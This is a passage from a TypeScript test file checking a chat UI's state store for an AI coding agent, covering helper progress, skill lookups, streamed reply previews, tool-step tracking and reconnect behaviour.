    apply({ type: "helper_started", helper: 0, kind: "custom", model: null, step: "t1", agent: "rev", description: "find totals", prompt: "look in src" }, 100);
    expect(helpers()[0]).toMatchObject({ step: "t1", agent: "rev", description: "find totals", prompt: "look in src", tools: null, last: null, answer: null });
    apply({ type: "helper_progress", helper: 0, tools: 3, last: "search", elapsed_secs: 4 });
    apply({ type: "helper_progress", helper: 9, tools: 5, last: "read", elapsed_secs: 4 });
    expect(helpers()[0]).toMatchObject({ tools: 3, last: "search" });
    apply({ type: "helper_ended", helper: 0, status: "ok", duration_secs: 5 }, 200);
    apply({ type: "helper_progress", helper: 0, tools: 8, last: "edit", elapsed_secs: 6 });
    expect(helpers()[0]).toMatchObject({ tools: 3, last: "search" });
    apply({ type: "helper_answer", helper: 0, text: "first" });
    apply({ type: "helper_answer", helper: 0, text: "second" });
    apply({ type: "helper_answer", helper: 4, text: "nobody" });
    expect(helpers()[0]!.answer).toBe("first");
    expect(helpers()).toHaveLength(1);
  });

  it("a helper's text is never logged and never written to browser storage", () => {
    const marker = "ac21_marker";
    const spies = (["log", "info", "warn", "error", "debug"] as const).map((k) => vi.spyOn(console, k).mockImplementation(() => {}));
    const store = vi.spyOn(Storage.prototype, "setItem");
    const apply = useStore.getState().apply;
    apply({ type: "helper_started", helper: 0, kind: "custom", model: null, step: "t1", agent: "rev", description: marker, prompt: marker }, 100);
    apply({ type: "helper_progress", helper: 0, tools: 1, last: "read", elapsed_secs: 1 });
    apply({ type: "helper_ended", helper: 0, status: "ok", duration_secs: 1 }, 200);
    apply({ type: "helper_answer", helper: 0, text: marker });
    useStore.getState().clearHelperDetails();
    for (const spy of spies) expect(spy).not.toHaveBeenCalled();
    expect(store).not.toHaveBeenCalled();
    spies.forEach((spy) => spy.mockRestore());
    store.mockRestore();
  });

  it("clearHelperDetails drops the description, prompt and answer of every helper and the pending show request; counts and states stay", () => {
    const apply = useStore.getState().apply;
    apply({ type: "helper_started", helper: 0, kind: "fork", model: null, step: "t1", description: "d", prompt: "p" }, 100);
    apply({ type: "helper_answer", helper: 0, text: "a" });
    apply({ type: "helper_progress", helper: 0, tools: 2, last: "read", elapsed_secs: 1 });
    useStore.getState().showStep("t1");
    expect(useStore.getState().showStepRequest).toEqual({ id: "t1", n: 1 });
    useStore.getState().showStep("t1");
    expect(useStore.getState().showStepRequest).toEqual({ id: "t1", n: 2 });
    useStore.getState().clearHelperDetails();
    expect(helpers()[0]).toMatchObject({ description: null, prompt: null, answer: null, tools: 2, step: "t1", status: "running" });
    expect(useStore.getState().showStepRequest).toBeNull();
  });

  it("a helper stopped by a drop of the socket is settled by its real end in the same turn, but one of an earlier turn is not", () => {
    const apply = useStore.getState().apply;
    apply({ type: "turn_started" }, 50);
    started(0, 100);
    useStore.getState().setConnection("closed");
    expect(helpers()[0]!.status).toBe("stopped");
    // The reattached socket replays the turn that was running: the same turn, so the helper's real end still counts.
    useStore.getState().setConnection("open");
    apply({ type: "turn_started" }, 400);
    apply({ type: "helper_ended", helper: 0, status: "ok", duration_secs: 3 }, 500);
    expect(helpers()[0]).toMatchObject({ status: "ok", endedAt: 500, durationSecs: 3 });
  });

  it("a new turn drops the text of the earlier turn's helpers, and the step unless the helper went on in the background", () => {
    const apply = useStore.getState().apply;
    apply({ type: "turn_started" }, 50);
    apply({ type: "helper_started", helper: 0, kind: "fork", model: null, step: "t1", description: "d", prompt: "p", background: true }, 100);
    apply({ type: "helper_answer", helper: 0, text: "a" });
    apply({ type: "helper_started", helper: 1, kind: "fork", model: null, step: "t2", description: "d", prompt: "p" }, 110);
    apply({ type: "helper_ended", helper: 1, status: "ok", duration_secs: 1 }, 120);
    expect(helpers()[0]).toMatchObject({ background: true, description: "d" });
    apply({ type: "turn_ended", stop_reason: "done" }, 200);
    apply({ type: "turn_started" }, 300);
    // Its step is chela's tool call id, which tells whether it is still working in the background.
    expect(helpers()[0]).toMatchObject({ status: "background", step: "t1", description: null, prompt: null, answer: null });
    expect(helpers()[1]).toMatchObject({ status: "ok", step: null, description: null, prompt: null, answer: null });
  });

  it("a dangling helper becomes stopped when the turn ends, the agent stops, a new turn starts or the socket drops", () => {
    const cases: [string, () => void][] = [
      ["turn_ended", () => useStore.getState().apply({ type: "turn_ended", stop_reason: "done" }, 900)],
      ["agent_stopped", () => useStore.getState().apply({ type: "agent_stopped", reason: "chela_ended" }, 900)],
      ["turn_started", () => useStore.getState().apply({ type: "turn_started" }, 900)],
      ["drop", () => useStore.getState().setConnection("closed")],
    ];
    for (const [name, trigger] of cases) {
      useStore.setState(useStore.getInitialState(), true);
      useStore.getState().apply({ type: "turn_started" }, 50);
      started(0, 100);
      useStore.getState().apply({ type: "helper_started", helper: 1, kind: "general", model: null }, 110);
      useStore.getState().apply({ type: "helper_ended", helper: 1, status: "ok", duration_secs: null }, 120);
      trigger();
      expect(helpers().map((h) => h.status), name).toEqual(["stopped", "ok"]);
      // A late end for a stopped helper changes nothing.
      useStore.getState().apply({ type: "helper_ended", helper: 0, status: "ok", duration_secs: 3 }, 1000);
      expect(helpers()[0]!.status, name).toBe("stopped");
    }
  });

  it("keeps helpers across a reconnect and bounds their number", () => {
    started(0, 1);
    useStore.getState().setConnection("closed");
    useStore.getState().setConnection("open");
    expect(helpers()).toHaveLength(1);
    useStore.setState({ running: true }); // a new turn after the reconnect
    for (let i = 1; i < HELPER_LIMIT + 5; i++) started(i, i);
    expect(helpers()).toHaveLength(HELPER_LIMIT);
  });

  it("announces a start and a finish once each through Activity", () => {
    useStore.getState().apply({ type: "activity", category: "helper_started" });
    useStore.getState().apply({ type: "activity", category: "helper_finished" });
    expect(useStore.getState().activity.map((a) => a.category)).toEqual(["helper_started", "helper_finished"]);
  });
});

describe("skill details (D2): one request out, the reply matched by id", () => {
  const st = () => useStore.getState();
  beforeEach(() => st().apply({ type: "task_info", folder: "~/a", sandbox: null, model: null, provider: "chatgpt", skills: 1, connectors: 0, confined: true, skill_details: true }));
  const reply = (id: string, body: object) => st().apply({ type: "skill_info", id, ...body } as never);

  it("opening a skill shows loading with an id of its own; the reply with that id fills it in", () => {
    st().skillAsk("format");
    expect(st().skillDetail).toEqual({ name: "format", status: "loading" });
    const out = st().skillOut!;
    expect(out).toEqual({ id: "s1", name: "format" });
    reply(out.id, { status: "ok", description: "Formats code" });
    expect(st().skillDetail).toEqual({ name: "format", status: "ok", description: "Formats code" });
    expect(st().skillOut).toBeNull();
  });
  it.each(["none", "unavailable"] as const)("a %s reply is shown as that state", (status) => {
    st().skillAsk("format");
    reply("s1", { status });
    expect(st().skillDetail).toEqual({ name: "format", status });
  });
  it("a reply with another id, or after Back, is ignored", () => {
    st().skillAsk("format");
    reply("s9", { status: "ok", description: "stale" });
    expect(st().skillDetail).toEqual({ name: "format", status: "loading" });
    st().skillClose();
    expect(st().skillDetail).toBeNull();
    reply("s1", { status: "ok", description: "late" });
    expect(st().skillDetail).toBeNull();
  });
  it("a newer ask replaces the one out: only its reply counts", () => {
    st().skillAsk("a");
    st().skillAsk("b");
    expect(st().skillOut).toEqual({ id: "s2", name: "b" });
    reply("s1", { status: "ok", description: "for a" });
    expect(st().skillDetail).toEqual({ name: "b", status: "loading" });
  });
  it("a bridge that does not say it answers skill_info is never asked", () => {
    st().apply({ type: "task_info", folder: "~/a", sandbox: null, model: null, provider: "chatgpt", skills: 1, connectors: 0, confined: true });
    st().skillAsk("format");
    expect(st().skillDetail).toEqual({ name: "format", status: "unavailable" });
    expect(st().skillOut).toBeNull();
  });
  it("a skill with no known file shows as having no description, with no request", () => {
    st().skillAsk("x", false);
    expect(st().skillDetail).toEqual({ name: "x", status: "none" });
    expect(st().skillOut).toBeNull();
  });
  it("an error tied to the request, a failed send, lost events or a new socket read as unavailable", () => {
    st().skillAsk("a");
    st().apply({ type: "error", code: "agent_stopped", id: "s1" });
    expect(st().skillDetail).toEqual({ name: "a", status: "unavailable" });
    expect(st().error).toBeNull();
    st().skillAsk("b");
    st().skillFailed("s9"); // not the one out: nothing changes
    expect(st().skillDetail).toEqual({ name: "b", status: "loading" });
    st().skillFailed("s2");
    expect(st().skillDetail).toEqual({ name: "b", status: "unavailable" });
    st().skillAsk("c");
    st().apply({ type: "error", code: "events_lost" });
    expect(st().skillDetail).toEqual({ name: "c", status: "unavailable" });
    st().skillAsk("d");
    st().setConnection("closed");
    expect(st().skillDetail).toEqual({ name: "d", status: "unavailable" });
    expect(st().skillOut).toBeNull();
  });
});

describe("streamed reply and tool steps (#467)", () => {
  const apply = (e: Parameters<ReturnType<typeof useStore.getState>["apply"]>[0], now?: number) => useStore.getState().apply(e, now);
  const reply = () => useStore.getState().messages.at(-1)!;

  it("T-U2: text_delta accumulates into the preview and never into the text", () => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "Hel" });
    apply({ type: "text_delta", text: "lo" });
    expect(reply()).toMatchObject({ text: "", preview: "Hello" });
  });

  it("a delta outside a turn is ignored", () => {
    apply({ type: "text_delta", text: "x" });
    expect(useStore.getState().messages).toEqual([]);
  });

  it("T-U3: the authoritative text replaces a different preview", () => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "draft wording" });
    apply({ type: "text", text: "Final wording" });
    expect(reply()).toEqual({ id: reply().id, role: "assistant", text: "Final wording" });
  });

  describe("turn_phase (#481)", () => {
    const phase = () => useStore.getState().phase;
    it("plan is kept while the turn runs and is cleared by the next tool call", () => {
      apply({ type: "turn_started" });
      apply({ type: "turn_phase", phase: "plan" });
      expect(phase()).toBe("plan");
      apply({ type: "tool_started", id: "a", name: "bash", detail: { kind: "command" } });
      expect(phase()).toBeNull();
    });
    it("is ignored when no turn runs", () => {
      apply({ type: "turn_phase", phase: "plan" });
      expect(phase()).toBeNull();
    });
    it.each([
      ["authoritative reply text", { type: "text", text: "Hi" } as const],
      ["a reply preview", { type: "text_delta", text: "Hi" } as const],
      ["another phase", { type: "turn_phase", phase: "other" } as const],
      ["the end of the turn", { type: "turn_ended", stop_reason: "end_turn" } as const],
    ])("is cleared by %s", (_name, event) => {
      apply({ type: "turn_started" });
      apply({ type: "turn_phase", phase: "plan" });
      apply(event);
      expect(phase()).toBeNull();
    });
    it("a hidden tool call after a phase report clears it, and the report that follows sets it again", () => {
      apply({ type: "turn_started" });
      apply({ type: "turn_phase", phase: "plan" });
      apply({ type: "reply_continues" });
      expect(phase()).toBeNull();
      apply({ type: "turn_phase", phase: "plan" });
      expect(phase()).toBe("plan");
    });
    it("a reattach replay (the turn, its steps, then the phase) keeps the phase after the steps (#484)", () => {
      apply({ type: "turn_started" });
      apply({ type: "tool_started", id: "a", name: "bash", detail: { kind: "command" } });
      apply({ type: "tool_finished", id: "a", ok: true, code: "ok" });
      apply({ type: "turn_phase", phase: "plan" });
      expect(phase()).toBe("plan");
      expect(useStore.getState().steps).toHaveLength(1);
    });
    it("a new turn starts with none", () => {
      apply({ type: "turn_started" });
      apply({ type: "turn_phase", phase: "plan" });
      apply({ type: "turn_started" });
      expect(phase()).toBeNull();
    });
  });

  it("a hidden bookkeeping call does not cut the reply's streaming (#476)", () => {
    // The bridge sends the frame below in place of a tool_started for a call it does not show.
    const frame = parseEvent('{"type":"reply_continues"}');
    expect(frame).toEqual({ type: "reply_continues" });
    apply({ type: "turn_started" });
    apply({ type: "text", text: "First part. " });
    apply(frame!);
    apply({ type: "text_delta", text: "second part" });
    expect(reply()).toMatchObject({ text: "First part. ", preview: "second part" });
    // Without the frame the delta after the authoritative text is a late one and is dropped.
    apply({ type: "text", text: "second part" });
    apply({ type: "text_delta", text: " late" });
    expect(reply().preview).toBeUndefined();
  });

  it("a shell result chela did not report is an unmarked step, not a failure (#476)", () => {
    const frame = parseEvent('{"type":"tool_finished","id":"b","ok":true,"code":"unknown"}');
    expect(frame).toEqual({ type: "tool_finished", id: "b", ok: true, code: "unknown" });
    apply({ type: "turn_started" });
    apply({ type: "tool_started", id: "b", name: "bash", detail: { kind: "command", subject: "python3" } });
    apply(frame!);
    const st = useStore.getState();
    expect(st.steps[0]).toMatchObject({ status: "unknown" });
    expect(st.stepFailed).toBe(0);
    expect(parseEvent('{"type":"activity","category":"action_blocked"}')).toEqual({ type: "activity", category: "action_blocked" });
  });

  it("T-U4: reset without Stop discards the old attempt; retry deltas start from scratch", () => {
    apply({ type: "turn_started" });
    apply({ type: "text", text: "kept" });
    apply({ type: "reply_continues" });
    apply({ type: "text_delta", text: "gone" });
    expect(reply().preview).toBe("gone");
    apply({ type: "text_delta_reset" });
    expect(reply()).toMatchObject({ text: "kept" });
    expect(reply().preview).toBeUndefined();
    const before = useStore.getState().messages;
    apply({ type: "text_delta_reset" });
    expect(useStore.getState().messages).toBe(before);
    apply({ type: "text_delta", text: " retry" });
    expect(reply().preview).toBe(" retry");
  });

  it("T-U5: Stop keeps the withdrawn preview visible until interrupted, then keeps it as incomplete text", () => {
    apply({ type: "turn_started" });
    apply({ type: "text", text: "First. " });
    apply({ type: "reply_continues" });
    apply({ type: "text_delta", text: "never confirmed" });
    useStore.getState().addUser("next", "queued");
    useStore.getState().noteStop();
    apply({ type: "text_delta_reset" });
    const before = useStore.getState().messages[0]!;
    expect(before).toMatchObject({ text: "First. ", preview: "never confirmed" });
    apply({ type: "turn_ended", stop_reason: "interrupted" });
    const state = useStore.getState();
    expect(state.messages[0]).toEqual({ id: before.id, role: "assistant", text: "First. never confirmed", incomplete: true });
    expect(state.turnOwner).toBe(before.id);
    expect(state.stoppedByYou).toBe(true);
    apply({ type: "turn_started" });
    apply({ type: "text", text: "New reply." });
    expect(reply().text).toBe("New reply.");
    expect(useStore.getState().messages[0]).toBe(state.messages[0]);
  });

  it.each(["interrupted", "done"])("keeps a standing preview without a reset at %s", (stop_reason) => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "lost message" });
    apply({ type: "turn_ended", stop_reason });
    expect(reply()).toMatchObject({ text: "lost message", incomplete: true });
    expect(reply().preview).toBeUndefined();
    expect(useStore.getState().lastEnd).toBe(stop_reason === "done" ? "clean" : "interrupted");
  });

  it("the final tail and a stopped agent keep the preview; any other end of the connection does not", () => {
    const cut = (end: () => void) => {
      useStore.setState(useStore.getInitialState(), true);
      useStore.getState().setConnection("open");
      apply({ type: "turn_started" });
      apply({ type: "text", text: "A. " });
      apply({ type: "reply_continues" });
      apply({ type: "text_delta", text: "B" });
      end();
      expect(reply()).toMatchObject({ incomplete: true });
      expect(reply().preview).toBeUndefined();
      return reply().text;
    };
    expect(cut(() => useStore.getState().setConnection("terminal", true))).toBe("A. B");
    expect(cut(() => apply({ type: "agent_stopped", reason: "chela_ended" }))).toBe("A. B");
    expect(cut(() => useStore.getState().setConnection("closed"))).toBe("A. ");
    expect(cut(() => useStore.getState().setConnection("terminal"))).toBe("A. ");
    expect(cut(() => apply({ type: "error", code: "events_lost" }))).toBe("A. ");
    expect(cut(() => useStore.getState().drop("bad_frame"))).toBe("A. ");
    expect(cut(() => { apply({ type: "turn_failed", reason: "unknown" }); useStore.getState().setConnection("terminal", true); })).toBe("A. ");
  });

  it.each([false, true])("a new attempt replaces a withdrawn preview (authoritative: %s)", (authoritative) => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "old attempt" });
    useStore.getState().noteStop();
    apply({ type: "text_delta_reset" });
    if (authoritative) {
      apply({ type: "text", text: "new attempt" });
    } else {
      apply({ type: "text_delta", text: "new" });
      apply({ type: "text_delta", text: " attempt" });
      expect(reply().preview).toBe("new attempt");
    }
    apply({ type: "turn_ended", stop_reason: "interrupted" });
    expect(reply()).toMatchObject({ text: "new attempt", incomplete: true });
    expect(reply().withdrawn).toBeUndefined();
  });

  it.each([false, true])("a failed turn does not keep its preview (reset: %s)", (reset) => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "discard this" });
    if (reset) {
      useStore.getState().noteStop();
      apply({ type: "text_delta_reset" });
    }
    apply({ type: "turn_failed", reason: "unknown" });
    apply({ type: "turn_ended", stop_reason: "interrupted" });
    expect(reply()).toMatchObject({ text: "", incomplete: true, failure: "unknown" });
    expect(reply().preview).toBeUndefined();
    expect(useStore.getState().lastEnd).toBe("failed");
  });

  it("a reset clears the preview of an older reply too", () => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "old" });
    useStore.getState().addUser("next", "queued");
    apply({ type: "text_delta", text: "new" });
    useStore.getState().noteStop();
    apply({ type: "text_delta_reset" });
    expect(useStore.getState().messages.map((m) => [m.preview, m.withdrawn])).toEqual([[undefined, undefined], [undefined, undefined], ["new", true]]);
  });

  it.each(["error", "done_failure", "context_exhausted"])("the failure end %s alone also discards the preview", (stop_reason) => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "discard this" });
    apply({ type: "turn_ended", stop_reason });
    expect(reply()).toMatchObject({ text: "", incomplete: true });
  });

  it("tracks a step from running to ok / error, keeping the bridge's detail and a search's match count (never any output)", () => {
    apply({ type: "turn_started" }, 1000);
    apply({ type: "tool_started", id: "a", name: "bash", detail: { kind: "command", subject: "ls" } }, 2000);
    apply({ type: "tool_started", id: "a", name: "bash" }, 2100);
    apply({ type: "tool_started", id: "b", name: "read_file" }, 2200);
    expect(useStore.getState().steps).toHaveLength(2);
    apply({ type: "tool_finished", id: "a", ok: true, code: "ok" }, 3000);
    apply({ type: "tool_finished", id: "b", ok: false, code: "error" }, 3100);
    apply({ type: "tool_finished", id: "zz", ok: true, code: "ok" }, 3200);
    expect(useStore.getState().steps).toEqual([
      { id: "a", name: "bash", detail: { kind: "command", subject: "ls" }, status: "ok", startedAt: 2000, endedAt: 3000 },
      { id: "b", name: "read_file", status: "error", reason: { code: "error" }, startedAt: 2200, endedAt: 3100 },
    ]);
  });

  it("replaces a running command's tail, ignores unrelated and late frames, and clears it on close", () => {
    const output = (id: string, lines: string[]) => apply({ type: "tool_output", id, lines });
    apply({ type: "turn_started" });
    apply({ type: "tool_started", id: "a", name: "mcp__chela__bash", detail: { kind: "command" } });
    apply({ type: "tool_started", id: "r", name: "read_file", detail: { kind: "read" } });
    apply({ type: "tool_started", id: "m", name: "monitor_start", detail: { kind: "command" } });
    const messages = useStore.getState().messages;
    output("missing", ["ignored"]);
    output("r", ["ignored"]);
    output("m", ["ignored"]);
    output("a", ["old", "same"]);
    output("a", ["same", "new"]);
    apply({ type: "tool_finished", id: "a", ok: true, code: "ok" });
    output("a", ["late"]);
    expect(useStore.getState().steps.map((step) => step.output)).toEqual([["same", "new"], undefined, undefined]);
    expect(useStore.getState().messages).toBe(messages);
    apply({ type: "turn_ended", stop_reason: "done" });
    expect(useStore.getState().steps[0]?.output).toEqual(["same", "new"]);
    useStore.getState().clearToolOutput();
    expect(useStore.getState().steps[0]?.output).toBeUndefined();
    // A command whose result never came gets no output once its turn is over.
    apply({ type: "turn_started" });
    apply({ type: "tool_started", id: "u", name: "bash", detail: { kind: "command" } });
    apply({ type: "turn_ended", stop_reason: "interrupted" });
    output("u", ["after the turn"]);
    expect(useStore.getState().steps[0]?.output).toBeUndefined();
  });

  it("keeps a command's text and why a call failed (#476)", () => {
    apply({ type: "turn_started" }, 1000);
    apply({ type: "tool_started", id: "a", name: "bash", detail: { kind: "command", subject: "git" }, command: "git status" }, 2000);
    apply({ type: "tool_started", id: "b", name: "bash", detail: { kind: "command", subject: "npm" }, command: "npm test" }, 2100);
    apply({ type: "tool_started", id: "c", name: "bash" }, 2200);
    apply({ type: "tool_finished", id: "a", ok: false, code: "exit", exit: 2 }, 3000);
    apply({ type: "tool_finished", id: "b", ok: true, code: "ok" }, 3100);
    apply({ type: "tool_finished", id: "c", ok: false, code: "timeout" }, 3200);
    const [a, b, c] = useStore.getState().steps;
    expect(a).toMatchObject({ command: "git status", status: "error", reason: { code: "exit", exit: 2 } });
    expect(b).toMatchObject({ command: "npm test", status: "ok" });
    expect(b!.reason).toBeUndefined();
    expect(c).toMatchObject({ status: "error", reason: { code: "timeout" } });
    expect(c!.command).toBeUndefined();
  });

  it("T-U7: keeps at most STEP_LIMIT steps, the newest", () => {
    apply({ type: "turn_started" });
    for (let i = 0; i < STEP_LIMIT + 5; i++) apply({ type: "tool_started", id: `t${i}`, name: "bash" });
    const steps = useStore.getState().steps;
    expect(steps).toHaveLength(STEP_LIMIT);
    expect(steps[0]!.id).toBe("t5");
  });

  it("ignores a step outside a turn and resets steps when the next turn starts", () => {
    apply({ type: "tool_started", id: "a", name: "bash" });
    expect(useStore.getState().steps).toEqual([]);
    apply({ type: "turn_started" });
    apply({ type: "tool_started", id: "a", name: "bash" });
    apply({ type: "turn_ended", stop_reason: "done" });
    apply({ type: "tool_started", id: "late", name: "bash" });
    expect(useStore.getState().steps.map((st) => st.id)).toEqual(["a"]);
    apply({ type: "turn_started" });
    expect(useStore.getState()).toMatchObject({ steps: [], turnSummary: null });
  });

  it("turn end stops running steps (neutral, not failed) and summarises the turn", () => {
    apply({ type: "turn_started" }, 1000);
    apply({ type: "tool_started", id: "a", name: "bash" }, 1500);
    apply({ type: "tool_started", id: "b", name: "bash" }, 1600);
    apply({ type: "tool_finished", id: "b", ok: false, code: "error" }, 1700);
    apply({ type: "turn_ended", stop_reason: "interrupted" }, 10_400);
    const s = useStore.getState();
    expect(s.steps.map((st) => st.status)).toEqual(["stopped", "error"]);
    expect(s.turnSummary).toEqual({ seconds: 9, steps: 2, failed: 1 });
  });

  it("keeps the step totals and the failure count apart from the capped rows", () => {
    apply({ type: "turn_started" }, 0);
    for (let i = 0; i < STEP_LIMIT + 50; i++) {
      apply({ type: "tool_started", id: `t${i}`, name: "bash" });
      if (i < 3) apply({ type: "tool_finished", id: `t${i}`, ok: false, code: "error" });
    }
    apply({ type: "turn_ended", stop_reason: "done" }, 4000);
    const s = useStore.getState();
    expect(s.steps).toHaveLength(STEP_LIMIT);
    expect(s.steps.some((st) => st.status === "error")).toBe(false); // the failures' rows were evicted
    expect(s.turnSummary).toEqual({ seconds: 4, steps: STEP_LIMIT + 50, failed: 3 });
  });

  it("ignores a late text_delta after the reply's text, and takes one again after a tool call opens the next segment", () => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "draft" });
    apply({ type: "text", text: "Final." });
    apply({ type: "text_delta", text: " late chunk" }); // arrives after the authoritative text
    expect(reply()).toEqual(expect.objectContaining({ text: "Final." }));
    expect(reply().preview).toBeUndefined();
    apply({ type: "tool_started", id: "a", name: "bash" }); // the next segment
    apply({ type: "text_delta", text: "Next " });
    expect(reply().preview).toBe("Next ");
    apply({ type: "text", text: "Next final." });
    apply({ type: "turn_ended", stop_reason: "done" });
    expect(reply()).toMatchObject({ text: "Final.Next final." });
    expect(reply().incomplete).toBeUndefined();
  });

  it("a delta before the text in the same turn is still a preview (the other ordering)", () => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "He" });
    apply({ type: "text_delta", text: "llo" });
    expect(reply().preview).toBe("Hello");
    apply({ type: "text", text: "Hello." });
    expect(reply()).toMatchObject({ text: "Hello." });
    expect(reply().preview).toBeUndefined();
  });

  it("a reattach mid-turn continues the same reply but keeps it incomplete, ignores previews, until an authoritative text arrives", () => {
    apply({ type: "turn_started" }, 0);
    apply({ type: "text", text: "Partway. " });
    apply({ type: "tool_started", id: "a", name: "read_file", detail: { kind: "read", subject: "n.md" } });
    const before = useStore.getState().messages.length;
    useStore.getState().setConnection("closed");
    expect(useStore.getState()).toMatchObject({ running: false, lastEnd: "interrupted" });
    useStore.getState().setConnection("open");
    // The bridge's replay: the turn, then the steps so far (one already finished).
    apply({ type: "turn_started" }, 5000);
    apply({ type: "tool_started", id: "a", name: "read_file", detail: { kind: "read", subject: "n.md" } }, 5000);
    apply({ type: "tool_finished", id: "a", ok: true, code: "ok" }, 5000);
    apply({ type: "tool_started", id: "b", name: "bash" }, 5000);
    const s = useStore.getState();
    expect(s.running).toBe(true);
    expect(s.messages).toHaveLength(before); // the same reply, not a second bubble
    expect(s.messages[s.messages.length - 1]).toMatchObject({ text: "Partway. ", incomplete: true }); // text said during the outage is unknown
    expect(s.steps.map((st) => [st.id, st.status])).toEqual([["a", "ok"], ["b", "running"]]);
    // A resumed preview is ignored: it would start mid-sentence.
    apply({ type: "text_delta", text: "mid-sentence" });
    expect(useStore.getState().messages[before - 1]!.preview).toBeUndefined();
    // A clean ending with no message since the reattach does not make the reply look whole.
    apply({ type: "turn_ended", stop_reason: "done" }, 6000);
    expect(useStore.getState().messages[before - 1]).toMatchObject({ incomplete: true });
  });

  it("a reply cut by a lost connection is never mixed with the answer to the prompt after it", () => {
    apply({ type: "turn_started" });
    apply({ type: "text", text: "A1. " });
    apply({ type: "reply_continues" });
    apply({ type: "text_delta", text: "A2" });
    useStore.getState().addUser("next", "queued");
    useStore.getState().setConnection("closed");
    useStore.getState().setConnection("open");
    apply({ type: "turn_started" });
    apply({ type: "text", text: "B." });
    apply({ type: "turn_ended", stop_reason: "done" });
    const messages = useStore.getState().messages;
    expect(messages.map((m) => m.text)).toEqual(["A1. ", "next", "B."]);
    expect(messages.map((m) => m.incomplete)).toEqual([true, undefined, undefined]);
  });

  it("text that arrives after lost events does not double the reply", () => {
    apply({ type: "turn_started" });
    apply({ type: "text_delta", text: "Half" });
    apply({ type: "error", code: "events_lost" });
    apply({ type: "text", text: "Half a thought" });
    expect(reply().text).toBe("Half a thought");
  });

  it("an authoritative text after the reattach makes the reply whole again", () => {
    apply({ type: "turn_started" }, 0);
    apply({ type: "text", text: "A. " });
    useStore.getState().setConnection("closed");
    useStore.getState().setConnection("open");
    apply({ type: "turn_started" }, 1000);
    apply({ type: "text", text: "B." });
    apply({ type: "text_delta", text: "late" }); // after the final text: ignored
    apply({ type: "turn_ended", stop_reason: "done" }, 2000);
    const last = useStore.getState().messages.at(-1)!;
    expect(last).toMatchObject({ text: "A. B." });
    expect(last.incomplete).toBeUndefined();
    expect(last.preview).toBeUndefined();
  });

  it("a failure for a step whose row was evicted still counts, and a replay's earlier steps join the totals", () => {
    apply({ type: "turn_started" }, 0);
    apply({ type: "earlier_steps", steps: 40, failed: 2 });
    for (let i = 0; i < STEP_LIMIT + 1; i++) apply({ type: "tool_started", id: `t${i}`, name: "bash" });
    expect(useStore.getState().steps.some((st) => st.id === "t0")).toBe(false);
    apply({ type: "tool_finished", id: "t0", ok: false, code: "error" }); // its row is gone
    apply({ type: "tool_finished", id: "t0", ok: true, code: "ok" }); // a repeat for a gone row does not count
    apply({ type: "turn_ended", stop_reason: "done" }, 1000);
    expect(useStore.getState().turnSummary).toEqual({ seconds: 1, steps: 40 + STEP_LIMIT + 1, failed: 3 });
  });

  it.each([
    ["cancelled", { sandbox: "workspace-write", ask: false }],
    ["applied", { sandbox: "read-only", ask: false }],
  ] as const)("keeps a switched model when a waiting Safety change is %s", (outcome, level) => {
    const info = { type: "task_info", folder: "~", sandbox: "workspace-write", model: "a", provider: "chatgpt", skills: null, connectors: null, confined: true } as const;
    const safety = { type: "safety", changeable: true, level: { sandbox: "workspace-write", ask: false }, pending: null, changing: null, failed: null, on_command: false, command_left: false, ask_before: false } as const;
    const same = () => {
      expect(useStore.getState().taskInfo).toMatchObject({ model: "b", provider: "anthropic" });
      expect(useStore.getState().modelNotes).toEqual([expect.objectContaining({ from: "a", model: "b" })]);
    };
    apply(info);
    apply(safety);
    apply({ type: "model_switched", model: "b", provider: "anthropic" });
    apply({ ...safety, pending: { sandbox: "read-only", ask: false } });
    same();
    if (outcome === "applied") apply({ ...safety, pending: null, changing: level });
    apply({ ...safety, level });
    same();
    // The new process, or a new socket, then reports itself: still no second line.
    apply({ ...info, sandbox: level.sandbox, model: "b", provider: "anthropic" });
    same();
    expect(useStore.getState().taskInfo?.sandbox).toBe(level.sandbox);
  });

  it("keeps a given-back message, with the files it carried, in its place in the saved chat", () => {
    const s = useStore.getState();
    s.addUser("one");
    const id = useStore.getState().addUser("two", "queued", undefined, undefined, { typed: "two", list: [{ name: "plan.md", nameOnly: false }] });
    useStore.getState().addUser("three");
    useStore.getState().promptFate(id, "not_sent");
    const saved = savedMessages(useStore.getState());
    expect(saved.map((m) => m.text.split("\n")[0])).toEqual(["one", "two", "three"]);
    expect(saved[1]).toMatchObject({ role: "user", promptStatus: "pending", incomplete: true });
    expect(saved[1]!.text).toContain('- "plan.md"');
    expect(useStore.getState().messages).toHaveLength(2);
  });

  it("keeps a refused prompt made before a steered row and a later message in its place", () => {
    const s = useStore.getState();
    const one = s.addUser("one");
    const refused = s.addUser("refused");
    s.apply({ type: "turn_started" });
    const reply = useStore.getState().messages.at(-1)!.id;
    s.addSteered(reply, "req", "steered");
    const later = s.addUser("later");
    s.promptFate(refused, "not_sent");
    const saved = savedMessages(useStore.getState());
    expect(saved.map((m) => m.id)).toEqual([one, refused, "steered-req", reply, later]);
  });

  it("keeps a refused prompt behind the messages a continued chat starts with", () => {
    useStore.setState({ messages: [{ id: "m-2", role: "user", text: "old" }, { id: "m-1", role: "assistant", text: "old reply" }] });
    const refused = useStore.getState().addUser("refused");
    useStore.getState().promptFate(refused, "not_sent");
    expect(savedMessages(useStore.getState()).map((m) => m.id)).toEqual(["m-2", "m-1", refused]);
  });

  it("keeps a refused prompt made after a steered row and its reply behind them", () => {
    const s = useStore.getState();
    const one = s.addUser("one");
    s.apply({ type: "turn_started" });
    const reply = useStore.getState().messages.at(-1)!.id;
    s.addSteered(reply, "req", "steered");
    const refused = s.addUser("refused");
    const later = s.addUser("later");
    s.promptFate(refused, "not_sent");
    expect(savedMessages(useStore.getState()).map((m) => m.id)).toEqual([one, "steered-req", reply, refused, later]);
  });

  it("model_switched updates the model and its provider together", () => {
    apply({ type: "task_info", folder: "~", sandbox: null, model: "a", provider: "chatgpt", skills: null, connectors: null, confined: false });
    apply({ type: "model_switched", model: "claude-x", provider: "anthropic" });
